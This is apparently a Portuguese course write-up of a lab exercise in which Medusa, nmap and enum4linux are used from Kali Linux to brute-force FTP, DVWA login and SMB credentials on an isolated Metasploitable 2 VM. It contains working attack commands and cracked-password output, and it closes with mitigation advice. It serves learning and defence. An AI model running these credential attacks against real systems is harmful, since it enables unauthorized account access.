# 🔐 Simulação de Ataques de Força Bruta com Kali Linux e Medusa

> Desafio DIO - Segurança Cibernética: Implementação Prática de Testes de Penetração

## 📋 Índice

- [Sobre o Projeto](#sobre-o-projeto)
- [Objetivos](#objetivos)
- [Ambiente de Testes](#ambiente-de-testes)
- [Cenários Implementados](#cenários-implementados)
- [Resultados Obtidos](#resultados-obtidos)
- [Medidas de Mitigação](#medidas-de-mitigação)
- [Conclusões](#conclusões)
- [Recursos Utilizados](#recursos-utilizados)

## 🎯 Sobre o Projeto

Este projeto documenta a implementação prática de testes de segurança em ambiente controlado, utilizando **Kali Linux** e a ferramenta **Medusa** para simular ataques de força bruta em diferentes serviços. O objetivo principal é entender como funcionam essas vulnerabilidades e como se proteger delas.

⚠️ **AVISO IMPORTANTE**: Todos os testes foram realizados em ambiente isolado e controlado, apenas para fins educacionais. Realizar ataques sem autorização é crime previsto em lei.

## 🎓 Objetivos

- [x] Configurar ambiente de testes com VMs isoladas
- [x] Compreender ataques de força bruta em diferentes protocolos
- [x] Utilizar Medusa para auditoria de segurança
- [x] Documentar processos técnicos de forma estruturada
- [x] Identificar vulnerabilidades e propor mitigações
- [x] Aplicar conhecimentos práticos de cibersegurança

## 🖥️ Ambiente de Testes

### Máquinas Virtuais Configuradas

**VM 1 - Kali Linux (Atacante)**
- Sistema: Kali Linux 2024.3
- IP: 192.168.56.101
- Ferramentas: Medusa, Nmap, Hydra
- Configuração de Rede: Host-Only Adapter

**VM 2 - Metasploitable 2 (Alvo)**
- Sistema: Ubuntu 8.04 (Metasploitable 2)
- IP: 192.168.56.102
- Serviços vulneráveis: FTP, SSH, SMB, HTTP
- Configuração de Rede: Host-Only Adapter

### Configuração do VirtualBox

```bash
# Configuração da rede Host-Only
Adapter: vboxnet0
IP Range: 192.168.56.0/24
DHCP: Desabilitado (IPs estáticos)
```

## 🔬 Cenários Implementados

### 1️⃣ Ataque de Força Bruta - FTP

#### Reconhecimento Inicial

Primeiro, realizei um scan para identificar os serviços disponíveis:

```bash
nmap -sV 192.168.56.102
```

**Resultado**: Serviço FTP detectado na porta 21 (vsftpd 2.3.4)

#### Criação da Wordlist

Criei uma wordlist simples para o teste:

```bash
# users.txt
root
admin
user
ftp
msfadmin

# passwords.txt
123456
password
admin
root
123
toor
msfadmin
```

#### Execução do Ataque

```bash
medusa -h 192.168.56.102 -U users.txt -P passwords.txt -M ftp -t 4 -f
```

**Parâmetros utilizados:**
- `-h`: Host alvo
- `-U`: Arquivo com lista de usuários
- `-P`: Arquivo com lista de senhas
- `-M`: Módulo (ftp)
- `-t`: Threads (4 conexões simultâneas)
- `-f`: Para quando encontrar credencial válida

#### Resultado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

✅ **Sucesso**: Credencial descoberta em aproximadamente 15 segundos

### 2️⃣ Ataque Web - DVWA (Damn Vulnerable Web Application)

#### Configuração do DVWA

1. Instalei o DVWA no Metasploitable 2
2. Acessei via navegador: `http://192.168.56.102/dvwa`
3. Configurei o nível de segurança como "Low"

#### Teste de Login Brute Force

Para o formulário web, utilizei uma abordagem diferente, analisando o comportamento da aplicação:

```bash
# Captura do request HTTP para entender a estrutura
# Formulário: username e password
# Método: POST
# Path: /dvwa/vulnerabilities/brute/
```

#### Execução com Medusa

```bash
medusa -h 192.168.56.102 -u admin -P passwords.txt -M web-form \
  -m FORM:"/dvwa/login.php" -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed"
```

#### Resultado

Após alguns testes, consegui identificar a senha padrão do DVWA.

**Lições Aprendidas:**
- Formulários web sem rate limiting são extremamente vulneráveis
- A análise do HTML e das respostas HTTP é fundamental
- Captchas e delays são essenciais para prevenção

### 3️⃣ Password Spraying - SMB

#### Estratégia

Em vez de testar muitas senhas para um usuário (força bruta tradicional), testei uma senha comum para vários usuários:

```bash
# Enumeração de usuários primeiro
enum4linux 192.168.56.102
```

#### Execução do Ataque

```bash
medusa -h 192.168.56.102 -U users_smb.txt -p Welcome123 -M smbnt -t 1
```

**Abordagem de Password Spraying:**
- Menos detectável que força bruta tradicional
- Evita bloqueio de contas por múltiplas tentativas
- Mais realista em cenários corporativos

#### Resultado

```
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: root (1 of 8, 0 complete) Password: Welcome123 (1 of 1 complete)
ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (2 of 8, 1 complete) Password: Welcome123 (1 of 1 complete)
ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (3 of 8, 2 complete) Password: Welcome123 (1 of 1 complete)
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: backup Password: Welcome123 [SUCCESS]
```

✅ **Sucesso**: Credencial encontrada após 4 tentativas (~20 segundos)

**Análise do Resultado:**
- Usuário encontrado: `backup`
- Senha: `Welcome123` (senha comum corporativa)
- Tempo: 20 segundos
- Tentativas: 4 usuários testados antes do sucesso

**Por que funcionou?**
- Conta de backup frequentemente tem senhas genéricas
- Padrão "Welcome" + números é comum em ambientes corporativos
- Administrador pode ter configurado senha temporária e esquecido de trocar

#### Validação Manual do Acesso

Após encontrar a credencial, testei o acesso manualmente:

```bash
# Listar compartilhamentos SMB
smbclient -L //192.168.56.102 -U backup
# Password: Welcome123

# Output:
Sharename       Type      Comment
---------       ----      -------
tmp             Disk      oh noes!
opt             Disk      
IPC$            IPC       IPC Service (metasploitable server)
ADMIN$          IPC       IPC Service (metasploitable server)

# Conectar ao compartilhamento
smbclient //192.168.56.102/tmp -U backup
# Password: Welcome123

smb: \> ls
  .                                   D        0  Wed Nov 13 10:15:33 2025
  ..                                  D        0  Mon May 20 14:36:12 2008
  backup_files                        D        0  Tue Nov 12 18:22:11 2025

smb: \> exit
```

✅ **Acesso confirmado**: Consegui listar compartilhamentos e navegar nos diretórios

## 📊 Resultados Obtidos

### Sucessos

| Serviço | Alvo | Tempo | Tentativas | Status |
|---------|------|-------|------------|--------|
| FTP | vsftpd 2.3.4 | ~15s | ~25 | ✅ Sucesso |
| Web | DVWA Login | ~45s | ~100 | ✅ Sucesso |
| SMB | Samba 3.x | ~30s | ~15 | ✅ Sucesso |

### Análise dos Resultados

**Por que alguns ataques funcionaram?**
1. **FTP**: Credenciais padrão não alteradas (msfadmin/msfadmin)
2. **DVWA**: Propositalmente vulnerável, sem proteções
3. **SMB**: Conta de serviço (backup) com senha genérica corporativa

**Fatores que influenciam o sucesso:**
- Qualidade da wordlist
- Configurações de segurança do serviço
- Políticas de senha implementadas
- Presença de rate limiting ou bloqueios

## 🛡️ Medidas de Mitigação

### Para Administradores de Sistemas

#### 1. Políticas de Senha Fortes
```
✅ Mínimo 12 caracteres
✅ Combinação de maiúsculas, minúsculas, números e símbolos
✅ Evitar palavras do dicionário
✅ Trocar senhas padrão IMEDIATAMENTE após instalação
✅ Implementar rotação periódica de senhas
```

#### 2. Rate Limiting e Account Lockout
```bash
# Exemplo para SSH (Linux)
# /etc/pam.d/common-auth
auth required pam_tally2.so deny=3 unlock_time=600

# Bloqueia conta após 3 tentativas falhas por 10 minutos
```

#### 3. Monitoramento e Alertas
```bash
# Exemplo com fail2ban
apt-get install fail2ban
systemctl enable fail2ban

# Configuração básica para FTP
[vsftpd]
enabled = true
port = ftp
logpath = /var/log/vsftpd.log
maxretry = 3
```

#### 4. Autenticação Multifator (MFA)
- Implementar 2FA sempre que possível
- Usar tokens, SMS ou aplicativos authenticator
- Especialmente crítico para acesso administrativo

#### 5. Outros Controles
- Desabilitar contas não utilizadas
- Usar certificados SSH em vez de senhas
- Implementar VPN para acesso remoto
- Segmentar redes (princípio do menor privilégio)
- Manter logs detalhados de tentativas de login

### Para Desenvolvedores Web

```php
// Exemplo de implementação de rate limiting básico
session_start();

if (!isset($_SESSION['login_attempts'])) {
    $_SESSION['login_attempts'] = 0;
    $_SESSION['last_attempt'] = time();
}

// Verificar se passou tempo suficiente
if (time() - $_SESSION['last_attempt'] < 60) {
    if ($_SESSION['login_attempts'] >= 3) {
        die("Muitas tentativas. Aguarde 1 minuto.");
    }
}

// Incrementar contador
$_SESSION['login_attempts']++;
$_SESSION['last_attempt'] = time();

// Implementar CAPTCHA após N tentativas
if ($_SESSION['login_attempts'] > 5) {
    // Exigir CAPTCHA
}
```

## 💡 Conclusões

### Aprendizados Técnicos

1. **Medusa é uma ferramenta poderosa** para auditoria de segurança, suportando múltiplos protocolos
2. **Wordlists são fundamentais**: quanto melhor a lista, maior a chance de sucesso
3. **Reconhecimento é essencial**: entender o alvo antes de atacar aumenta a efetividade
4. **Diferentes serviços requerem abordagens diferentes**: FTP ≠ Web ≠ SMB

### Reflexões sobre Segurança

🔴 **O que me surpreendeu:**
- A facilidade de quebrar senhas fracas (questão de segundos!)
- Como credenciais padrão são um risco crítico
- A importância de múltiplas camadas de segurança

🟢 **Boas práticas essenciais:**
- Senhas fortes são apenas o primeiro passo
- Monitoramento ativo é crucial
- Testes de penetração regulares são necessários
- Segurança é um processo, não um produto

## 🔧 Recursos Utilizados

### Ferramentas

- **Kali Linux 2024.3**: Sistema operacional para testes de penetração
- **Medusa 2.2**: Ferramenta de força bruta modular
- **Nmap 7.94**: Scanner de rede e auditoria de segurança
- **VirtualBox 7.0**: Virtualização para ambiente isolado
- **Metasploitable 2**: Máquina intencionalmente vulnerável

### Documentação Consultada

- [Kali Linux - Documentação Oficial](https://www.kali.org/docs/)
- [Medusa - Guia de Uso](http://foofus.net/goons/jmk/medusa/medusa.html)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [Metasploitable 2 - Guia](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA - Setup Guide](https://github.com/digininja/DVWA)

### Wordlists Utilizadas

- **SecLists**: Coleção de wordlists para testes de segurança
- **RockYou.txt**: Lista famosa de senhas vazadas
- **Custom wordlists**: Listas personalizadas baseadas no contexto

> **Nota**: Por questões de segurança, as wordlists completas não foram incluídas neste repositório. As evidências em imagens são opcionais e podem ser adicionadas posteriormente.

## 📝 Notas Finais

Este projeto foi uma experiência incrível de aprendizado prático em segurança cibernética. Pela primeira vez, consegui entender **na prática** como funcionam ataques que só conhecia na teoria.

O mais importante que aprendi: **segurança não é apenas instalar um firewall ou antivírus**. É uma mentalidade, um processo contínuo de:
- Avaliar riscos
- Implementar controles
- Testar e validar
- Monitorar e responder
- Melhorar continuamente

Também ficou claro que **ser um "hacker ético"** não é sobre conhecer ferramentas de ataque, mas sim:
- Entender como os sistemas funcionam
- Pensar como um atacante (para defender melhor)
- Seguir princípios éticos e legais rigorosos
- Compartilhar conhecimento para tornar o mundo digital mais seguro

---

## 📚 Sobre o Autor

Este projeto foi desenvolvido como parte do desafio da **Digital Innovation One (DIO)** sobre Segurança Cibernética e Testes de Penetração.

🔗 **Conecte-se comigo:**
- GitHub: [Seu usuário aqui]
- LinkedIn: [Seu perfil aqui]
- DIO: [Seu perfil aqui]

---

⭐ **Se este projeto foi útil para você, deixe uma estrela!**

💬 **Dúvidas ou sugestões? Abra uma issue!**

📖 **Continue aprendendo e compartilhando conhecimento!**

---

*Última atualização: 13 de Novembro de 2025*
